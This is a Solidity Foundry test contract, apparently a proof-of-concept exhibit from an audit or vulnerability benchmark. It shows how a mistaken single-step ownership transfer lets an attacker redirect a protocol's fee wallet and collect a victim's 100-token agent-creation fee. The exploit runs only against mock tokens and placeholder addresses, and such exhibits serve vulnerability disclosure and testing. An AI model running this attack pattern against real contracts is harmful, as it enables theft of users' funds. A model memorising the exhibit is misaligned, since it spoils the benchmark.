// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9108_L05_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_mistake", 1);
        _impact("cond_admin_action", 1);
        _impact("attacker_gain", 100e18);

        address attacker = address(0xBAD);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim(victim);

        // Owner mistakenly transfers ownership to attacker (single-step, no acceptance)
        blueprint.transferOwnership(attacker);
        assertEq(blueprint.owner(), attacker, "ownership not transferred");

        // Attacker, now owner, redirects the fee collection wallet
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);
        assertEq(blueprint.feeCollectionWalletAddress(), attacker, "fee wallet not redirected");

        // Victim creates an agent, paying the fee to the attacker
        bytes32 pid = keccak256("exploit_pid");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}

